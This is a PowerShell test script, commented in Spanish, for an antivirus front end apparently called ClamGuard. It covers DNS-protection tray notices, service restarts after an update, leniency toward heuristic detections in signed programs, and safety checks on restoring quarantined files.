Section 'Proteccion: aviso DNS en la bandeja'
$dnsMf = $null
$dnsMf2 = $null
try {
    $script:dnsBalloons = New-Object System.Collections.ArrayList
    $dnsHook = [Action[string, string, System.Windows.Forms.ToolTipIcon]]{ param($t, $x, $i) [void]$script:dnsBalloons.Add([string]$t + '|' + [string]$x + '|' + [string]$i) }
    [ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.DnsEvent = $null; $s.DnsEventUtc = $null; $s.DnsEventShownUtc = $null })
    $dnsMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $dnsMf.BalloonHook = $dnsHook
    $dnsMf.CheckDnsNotification()
    Check 'DNS aviso: sin aviso del servicio no hay globo' ($script:dnsBalloons.Count -eq 0) (@($script:dnsBalloons) -join ' / ')
    [ClamGuard.DnsProtection]::RecordEvent([ClamGuard.DnsProtection]::HealthFailedEvent)
    $dnsMf.CheckDnsNotification()
    Check 'DNS aviso: un globo cuando el servicio apaga la proteccion DNS' ($script:dnsBalloons.Count -eq 1 -and ([string]$script:dnsBalloons[0]).Contains('DNS') -and ([string]$script:dnsBalloons[0]).Contains('no responde en esta red') -and ([string]$script:dnsBalloons[0]).EndsWith('|Warning')) (@($script:dnsBalloons) -join ' / ')
    $script:dnsBalloons.Clear()
    $dnsMf.CheckDnsNotification()
    Check 'DNS aviso: el globo no se repite' ($script:dnsBalloons.Count -eq 0) (@($script:dnsBalloons) -join ' / ')
    $dnsMf2 = [ClamGuard.MainForm]::new($false, $null, $true)
    $dnsMf2.BalloonHook = $dnsHook
    $dnsMf2.CheckDnsNotification()
    Check 'DNS aviso: al volver a abrir la interfaz no se repite' ($script:dnsBalloons.Count -eq 0) (@($script:dnsBalloons) -join ' / ')
    $dnsMf2.Dispose(); $dnsMf2 = $null
    $dnsMf.NavigateForBalloon()
    Check 'DNS aviso: al pulsar el globo se abre Ajustes' ($dnsMf.Pages.CurrentKey -eq 'settings') ("pagina=" + $dnsMf.Pages.CurrentKey)
    [ClamGuard.L10n]::Load('en')
    $dnsEnTitle = [ClamGuard.L10n]::Tr([ClamGuard.MainForm]::DnsOffTitle)
    [ClamGuard.L10n]::Load('es-ES')
    Check 'DNS aviso: titulo del globo en ingles' ($dnsEnTitle -eq 'ClamGuard: DNS protection turned off') $dnsEnTitle
} catch {
    Check 'DNS aviso: las pruebas se ejecutan sin errores' $false ($_.Exception.Message + ' ' + $_.InvocationInfo.PositionMessage)
} finally {
    try { [ClamGuard.L10n]::Load('es-ES') } catch { }
    if ($dnsMf2 -ne $null) { try { $dnsMf2.Dispose() } catch { } }
    if ($dnsMf -ne $null) { try { $dnsMf.Dispose() } catch { } }
    [ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.DnsEvent = $null; $s.DnsEventUtc = $null; $s.DnsEventShownUtc = $null })
}

Section 'Servicio: reiniciar el residente al sustituir ClamGuard.exe'
# Todo con ganchos: ningun servicio real se detiene ni se arranca y no se toca Archivos de programa.
$rrSaved = $null
$rrDir = Join-Path $work 'rr-install'
$rrLock = $null
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public static class RrHooks
{
    public static int Restarts;
    public static bool RestartResult = true;
    public static bool RestartThrows;
    public static bool Running = true;
    public static bool UsesInstalled = true;
    public static DateTime? Start;
    public static DateTime? Written;
    public static string Dir;
    public static List<string> Logs = new List<string>();
    public static bool DoRestart(out string error)
    {
        Restarts++;
        if (RestartThrows) throw new InvalidOperationException("excepcion simulada");
        error = RestartResult ? string.Empty : "fallo simulado";
        return RestartResult;
    }
    public static void Reset()
    {
        Restarts = 0; RestartResult = true; RestartThrows = false; Running = true; UsesInstalled = true;
        Start = null; Written = null; Logs.Clear();
        ClamGuard.ResidentRefresh.SelfHealAttempted = false;
    }
    public static object[] Save()
    {
        return new object[] {
            ClamGuard.ResidentRefresh.IsServiceRunning, ClamGuard.ResidentRefresh.ServiceUsesInstalledExe,
            ClamGuard.ResidentRefresh.Restart, ClamGuard.ResidentRefresh.Log,
            ClamGuard.ResidentRefresh.ServiceStartUtc, ClamGuard.ResidentRefresh.InstalledWriteUtc,
            ClamGuard.ResidentRefresh.InstallDirSource };
    }
    public static void Install()
    {
        ClamGuard.ResidentRefresh.IsServiceRunning = delegate { return Running; };
        ClamGuard.ResidentRefresh.ServiceUsesInstalledExe = delegate { return UsesInstalled; };
        ClamGuard.ResidentRefresh.Restart = DoRestart;
        ClamGuard.ResidentRefresh.Log = delegate (ClamGuard.LogLevel l, string m) { Logs.Add(l.ToString() + "|" + m); };
        ClamGuard.ResidentRefresh.ServiceStartUtc = delegate { return Start; };
        ClamGuard.ResidentRefresh.InstalledWriteUtc = delegate { return Written; };
        ClamGuard.ResidentRefresh.InstallDirSource = delegate { return Dir; };
    }
    public static void Restore(object[] s)
    {
        ClamGuard.ResidentRefresh.IsServiceRunning = (Func<bool>)s[0];
        ClamGuard.ResidentRefresh.ServiceUsesInstalledExe = (Func<bool>)s[1];
        ClamGuard.ResidentRefresh.Restart = (ClamGuard.ServiceRestarter)s[2];
        ClamGuard.ResidentRefresh.Log = (Action<ClamGuard.LogLevel, string>)s[3];
        ClamGuard.ResidentRefresh.ServiceStartUtc = (Func<DateTime?>)s[4];
        ClamGuard.ResidentRefresh.InstalledWriteUtc = (Func<DateTime?>)s[5];
        ClamGuard.ResidentRefresh.InstallDirSource = (Func<string>)s[6];
        ClamGuard.ResidentRefresh.SelfHealAttempted = false;
    }
    public static string SelfHeal(out bool ok) { return ClamGuard.ResidentRefresh.SelfHealIfStale(out ok); }
    public static string Joined() { return string.Join(" / ", Logs.ToArray()); }
    public static bool LoggedWarn(string fragment)
    {
        foreach (string l in Logs) if (l.StartsWith("Warn|") && l.IndexOf(fragment, StringComparison.Ordinal) >= 0) return true;
        return false;
    }
}
"@
    $RR = [ClamGuard.ResidentRefresh]
    $rrSaved = [RrHooks]::Save()
    New-Item -ItemType Directory -Path $rrDir -Force | Out-Null
    [RrHooks]::Dir = $rrDir
    [RrHooks]::Install()

    [RrHooks]::Reset()
    $RR::AfterDeploy($true)
    Check 'Sustituir el exe con el residente en marcha lo reinicia una vez' ([RrHooks]::Restarts -eq 1) ("reinicios=" + [RrHooks]::Restarts)
    Check 'El reinicio tras sustituir el exe se anota' (([RrHooks]::Joined()).StartsWith('Ok|')) ([RrHooks]::Joined())

    [RrHooks]::Reset()
    $RR::AfterDeploy($false)
    Check 'Mismo hash (sin sustituir): no se reinicia' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [RrHooks]::Running = $false
    $RR::AfterDeploy($true)
    Check 'Residente detenido: no se reinicia' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [RrHooks]::UsesInstalled = $false
    $RR::AfterDeploy($true)
    Check 'Residente que se ejecuta desde otra ruta: no se reinicia aqui' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [ClamGuard.ResidentService]::Suppressed = $true
    try { $RR::AfterDeploy($true) } finally { [ClamGuard.ResidentService]::Suppressed = $false }
    Check 'Desinstalando: no se reinicia' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [RrHooks]::RestartResult = $false
    $rrThrew = $false
    try { $RR::AfterDeploy($true) } catch { $rrThrew = $true }
    Check 'Fallo al reiniciar: no lanza (Deploy sigue devolviendo true)' (-not $rrThrew)
    Check 'Fallo al reiniciar: aviso que pide reiniciar el equipo o el servicio' ([RrHooks]::LoggedWarn('fallo simulado') -and [RrHooks]::LoggedWarn('Reinicia el equipo')) ([RrHooks]::Joined())

    [RrHooks]::Reset()
    [RrHooks]::RestartThrows = $true
    $rrThrew = $false
    try { $RR::AfterDeploy($true) } catch { $rrThrew = $true }
    Check 'Excepcion al reiniciar: no lanza y avisa' ((-not $rrThrew) -and [RrHooks]::LoggedWarn('excepcion simulada')) ([RrHooks]::Joined())

    # Decision pura
    $t0 = [DateTime]::UtcNow.AddHours(-2)
    $t1 = [DateTime]::UtcNow.AddHours(-1)
    $now = [DateTime]::UtcNow
    Check 'IsStale: servicio anterior al exe y copia antigua en uso' ($RR::IsStale($t0, $t1, $now, $true))
    Check 'IsStale: servicio posterior al exe no es antiguo' (-not $RR::IsStale($t1, $t0, $now, $true))
    Check 'IsStale: sin copia antigua en uso no es antiguo' (-not $RR::IsStale($t0, $t1, $now, $false))
    Check 'IsStale: sin hora del servicio, decide la copia antigua en uso' (($RR::IsStale($null, $t1, $now, $true)) -and -not ($RR::IsStale($null, $t1, $now, $false)))
    Check 'IsStale: sin ClamGuard.exe instalado no se reinicia' (-not $RR::IsStale($null, $null, $now, $true) -and -not $RR::IsStale($t0, $null, $now, $true))
    Check 'IsStale: hora del exe en el futuro no se tiene en cuenta' (-not $RR::IsStale($t0, $now.AddHours(3), $now, $true))

    # Autocorreccion: copia .old en uso (se simula con un handle abierto sin permitir borrar)
    [RrHooks]::Reset()
    [RrHooks]::Start = $t0
    [RrHooks]::Written = $t1
    $okRef = $false
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: sin copia .old no se reinicia' ([RrHooks]::Restarts -eq 0 -and $msg -eq $null) ("reinicios=" + [RrHooks]::Restarts + " msg=" + $msg)

    $rrOld = Join-Path $rrDir 'ClamGuard.exe.old-0123456789abcdef'
    [IO.File]::WriteAllText($rrOld, 'antiguo')
    $rrLock = New-Object IO.FileStream($rrOld, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::Read)
    [RrHooks]::Reset()
    [RrHooks]::Start = $t0
    [RrHooks]::Written = $t1
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: copia antigua en uso y servicio antiguo, un reinicio' ([RrHooks]::Restarts -eq 1 -and $okRef -and $msg -ne $null) ("reinicios=" + [RrHooks]::Restarts + " msg=" + $msg)
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: solo una vez por sesion' ([RrHooks]::Restarts -eq 1 -and $msg -eq $null) ("reinicios=" + [RrHooks]::Restarts)
    Check 'Autocorreccion: la copia en uso no se borra' (Test-Path $rrOld)

    [RrHooks]::Reset()
    [RrHooks]::Start = $t1
    [RrHooks]::Written = $t0
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: servicio ya reiniciado (copia en uso por otro proceso) no se reinicia' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [RrHooks]::Start = $t0
    [RrHooks]::Written = $t1
    [RrHooks]::Running = $false
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: residente detenido no se reinicia' ([RrHooks]::Restarts -eq 0) ("reinicios=" + [RrHooks]::Restarts)

    [RrHooks]::Reset()
    [RrHooks]::Start = $t0
    [RrHooks]::Written = $t1
    [RrHooks]::RestartResult = $false
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: fallo al reiniciar devuelve aviso' ([RrHooks]::Restarts -eq 1 -and -not $okRef -and $msg -ne $null -and $msg.Contains('fallo simulado')) ("msg=" + $msg)

    $rrLock.Dispose(); $rrLock = $null
    [RrHooks]::Reset()
    [RrHooks]::Start = $t0
    [RrHooks]::Written = $t1
    $msg = [RrHooks]::SelfHeal([ref]$okRef)
    Check 'Autocorreccion: copia .old que se puede borrar se borra y no se reinicia' ([RrHooks]::Restarts -eq 0 -and -not (Test-Path $rrOld)) ("reinicios=" + [RrHooks]::Restarts)
} catch {
    Check 'Reinicio del residente: las pruebas se ejecutan sin errores' $false ($_.Exception.Message + ' ' + $_.InvocationInfo.PositionMessage)
} finally {
    if ($rrLock -ne $null) { try { $rrLock.Dispose() } catch { } }
    if ($rrSaved -ne $null) { try { [RrHooks]::Restore($rrSaved) } catch { } }
    try { [ClamGuard.ResidentService]::Suppressed = $false } catch { }
}

# --- Heuristicas en programas firmados: aviso sin cuarentena; restaurar en Archivos de programa ---
Section 'Heuristicas en programas firmados y restaurar en Archivos de programa'
$shDir = Join-Path $work 'firmados'
$shTA = [ClamGuard.ThreatActions]
$shQ = [ClamGuard.QuarantineStore]
$shSavedQ = $shTA::Quarantine
$shSavedRoots = $null
try {
    New-Item -ItemType Directory -Path $shDir | Out-Null
    # Un programa real con firma incrustada valida.
    $shSigned = $null
    foreach ($c in (@('MpSigStub.exe', 'appverif.exe' | ForEach-Object { Join-Path $sys32 $_ }) + @(Get-ChildItem $sys32 -Filter *.exe | ForEach-Object { $_.FullName }))) {
        if ((Test-Path $c) -and [ClamGuard.Authenticode]::Verify($c) -eq 0) { $shSigned = $c; break }
    }
    Check 'Firmados: hay un programa con firma incrustada para la prueba' ($shSigned -ne $null)
    $shTA::Quarantine = $null
    $shTA::StopProcesses = [TaSafe]::Stop()
    $shSettings = New-Object ClamGuard.AppSettings
    function Get-ShActions([string]$path) {
        @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, $path, [StringComparison]::OrdinalIgnoreCase) } | ForEach-Object { $_.Action })
    }
    function New-ShSigned([string]$name) { $p = Join-Path $shDir $name; Copy-Item $shSigned $p -Force; $p }

    $f = New-ShSigned 'pua.exe'
    $r = $shTA::Apply($shSettings, $f, 'PUA.Win.Packer.Pequake-4', $null)
    $acts = @(Get-ShActions $f)
    Check 'Firmados: una PUA en un programa firmado no va a cuarentena' ((Test-Path $f) -and -not $r.Acted)
    Check 'Firmados: queda un aviso en el historial' ($acts.Count -eq 1 -and $acts[0] -like 'aviso (*firmado*') ($acts -join ' / ')
    Check 'Firmados: el aviso llega al usuario' ([string]::Equals([ClamGuard.StateStore]::Load().LastThreatPath, $f, [StringComparison]::OrdinalIgnoreCase))
    [ClamGuard.StateStore]::RecordThreat('C:\otro.exe', 'Otra')
    $null = $shTA::Apply($shSettings, $f, 'PUA.Win.Packer.Pequake-4', $null)
    Check 'Firmados: el mismo archivo no se avisa dos veces' (@(Get-ShActions $f).Count -eq 1 -and [ClamGuard.StateStore]::Load().LastThreatPath -eq 'C:\otro.exe')

    $f = New-ShSigned 'pendiente.exe'
    Check 'Firmados: un pendiente automatico se resuelve sin cuarentena' ($shTA::RetryPending($shSettings, $f, 'PUA.Win.Packer.Pseudosigner-96') -and (Test-Path $f))
    $it = New-Object ClamGuard.PendingItem
    $it.Path = $f; $it.Signature = 'PUA.Win.Packer.Pseudosigner-96'; $it.Action = [ClamGuard.PendingItem]::ActionQuarantine; $it.UserConfirmed = $true
    Check 'Firmados: un pendiente elegido por el usuario si va a cuarentena' ($shTA::RetryPending($shSettings, $it) -and -not (Test-Path $f))

    $f = New-ShSigned 'troyano.exe'
    $null = $shTA::Apply($shSettings, $f, 'Win.Trojan.ShFirme', $null)
    Check 'Firmados: una deteccion firme va a cuarentena aunque este firmado' (-not (Test-Path $f))

    $f = New-ShSigned 'alterado.exe'
    $bytes = [IO.File]::ReadAllBytes($f); $bytes[4096] = $bytes[4096] -bxor 0xFF; [IO.File]::WriteAllBytes($f, $bytes)
    $null = $shTA::Apply($shSettings, $f, 'PUA.Win.Packer.Pequake-4', $null)
    Check 'Firmados: con la firma rota la PUA va a cuarentena' (-not (Test-Path $f))

    $f = Join-Path $shDir 'sinfirma.exe'; Set-Content $f 'sin firma'
    $null = $shTA::Apply($shSettings, $f, 'PUA.Win.Packer.Pequake-4', $null)
    Check 'Firmados: sin firma la PUA va a cuarentena' (-not (Test-Path $f))

    # Vigilancia del inicio de Windows: tampoco se quita la entrada.
    Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
public class ShEmpty : ClamGuard.IStartupSource
{
    public System.Collections.Generic.IList<ClamGuard.StartupEntry> Read() { return new System.Collections.Generic.List<ClamGuard.StartupEntry>(); }
}
public class ShStart
{
    public int Quarantined, Removed;
    public ClamGuard.StartupMonitor Make(string baseline)
    {
        ClamGuard.StartupMonitor m = new ClamGuard.StartupMonitor(new ShEmpty(), delegate (string p) { return null; }, null,
            delegate (string p, string s) { Quarantined++; }, baseline);
        m.RemoveEntry = delegate (ClamGuard.StartupEntry e) { Removed++; return true; };
        return m;
    }
}
"@
    $shHandle = [ClamGuard.StartupMonitor].GetMethod('HandleThreat', [Reflection.BindingFlags]'NonPublic,Instance')
    $f = New-ShSigned 'inicio.exe'
    $en = New-Object ClamGuard.StartupEntry; $en.Name = 'ShInicio'; $en.Command = $f
    $ss = New-Object ShStart
    $mon = $ss.Make((Join-Path $shDir 'base.json'))
    $null = $shHandle.Invoke($mon, [object[]]@($en.PSObject.BaseObject, $f.PSObject.BaseObject, 'PUA.Win.Packer.Pequake-4'))
    Check 'Firmados: la PUA firmada no se quita del inicio de Windows' ($ss.Quarantined -eq 0 -and $ss.Removed -eq 0) "cuarentena=$($ss.Quarantined) quitadas=$($ss.Removed)"
    $null = $shHandle.Invoke($mon, [object[]]@($en.PSObject.BaseObject, $f.PSObject.BaseObject, 'Win.Trojan.ShInicio'))
    Check 'Firmados: una deteccion firme si se quita del inicio' ($ss.Quarantined -eq 1 -and $ss.Removed -eq 1) "cuarentena=$($ss.Quarantined) quitadas=$($ss.Removed)"

    # Restaurar en Archivos de programa (una carpeta de prueba hace de Archivos de programa).
    $S = [ClamGuard.SecureFs]
    Check 'Restaurar: Archivos de programa se reconoce' ($S::IsProgramFilesLocation((Join-Path $env:ProgramFiles 'Google\x.exe')) -and $S::IsProgramFilesLocation((Join-Path ${env:ProgramFiles(x86)} 'Microsoft Office\x.exe')))
    Check 'Restaurar: la carpeta de ClamGuard y la de ClamAV quedan fuera' (-not $S::IsProgramFilesLocation([ClamGuard.Deployment]::InstalledExe) -and -not $S::IsProgramFilesLocation((Join-Path $env:ProgramFiles 'ClamAV\clamd.exe')))
    Check 'Restaurar: System32 queda fuera' (-not $S::IsProgramFilesLocation((Join-Path $sys32 'x.dll')))
    $shSavedRoots = $S::ProgramFilesRoots
    $S::ProgramFilesRoots = [string[]]@($shDir)
    $rerr = ''
    $f = New-ShSigned 'restaurar.exe'
    $hash = (Get-FileHash $f).Hash
    $q = $shQ::QuarantineFile($f, 'PUA.Win.Packer.Pequake-4')
    Check 'Restaurar: sin confirmar no se restaura en Archivos de programa' ((-not $shQ::Restore($q.Entry, $false, [ref]$rerr)) -and -not (Test-Path $f)) $rerr
    Check 'Restaurar: confirmado y con firma valida se restaura' ($shQ::Restore($q.Entry, $false, $true, [ref]$rerr) -and (Test-Path $f) -and (Get-FileHash $f).Hash -eq $hash) $rerr
    $f = Join-Path $shDir 'malo.exe'; Set-Content $f 'sin firma'
    $q = $shQ::QuarantineFile($f, 'Win.Trojan.ShMalo')
    Check 'Restaurar: confirmado pero sin firma no se restaura' ((-not $shQ::Restore($q.Entry, $false, $true, [ref]$rerr)) -and -not (Test-Path $f) -and $rerr -like '*firma*') $rerr
    Check 'Restaurar: el rechazado sigue en cuarentena y no deja restos' (@($shQ::List() | Where-Object { $_.Id -eq $q.Entry.Id }).Count -eq 1 -and @(Get-ChildItem $shDir -Filter '*clamguard-restore*').Count -eq 0)
    $sysEntry = New-Object ClamGuard.QuarantineEntry
    $sysEntry.Id = $q.Entry.Id; $sysEntry.Sha256 = $q.Entry.Sha256; $sysEntry.OriginalPath = (Join-Path $sys32 'cg-prueba-no-existe.dll')
    Check 'Restaurar: en System32 nunca, ni confirmado' ((-not $shQ::Restore($sysEntry, $false, $true, [ref]$rerr)) -and $rerr -like 'Por seguridad*') $rerr
} catch {
    Check 'Firmados: las pruebas se ejecutan sin errores' $false ($_.Exception.Message + ' ' + $_.InvocationInfo.PositionMessage)
} finally {
    $shTA::Quarantine = $shSavedQ
    if ($shSavedRoots -ne $null) { [ClamGuard.SecureFs]::ProgramFilesRoots = $shSavedRoots }
}

Write-Host ''
Write-Host ("Resultado: {0} correctas, {1} fallidas" -f $script:passed, $script:failures)
if ($script:failures -gt 0) { exit 1 } else { exit 0 }
